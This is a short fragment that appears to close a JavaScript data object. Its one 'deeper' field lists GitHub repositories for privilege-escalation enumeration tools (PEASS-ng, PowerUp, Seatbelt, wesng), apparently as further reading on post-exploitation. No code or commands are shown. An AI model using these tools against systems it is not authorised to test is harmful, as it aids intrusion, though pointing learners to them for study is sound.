      deeper: "carlospolop/PEASS-ng · HarmJ0y/PowerUp · GhostPack/Seatbelt · bitsadmin/wesng"
    }
  ]
});
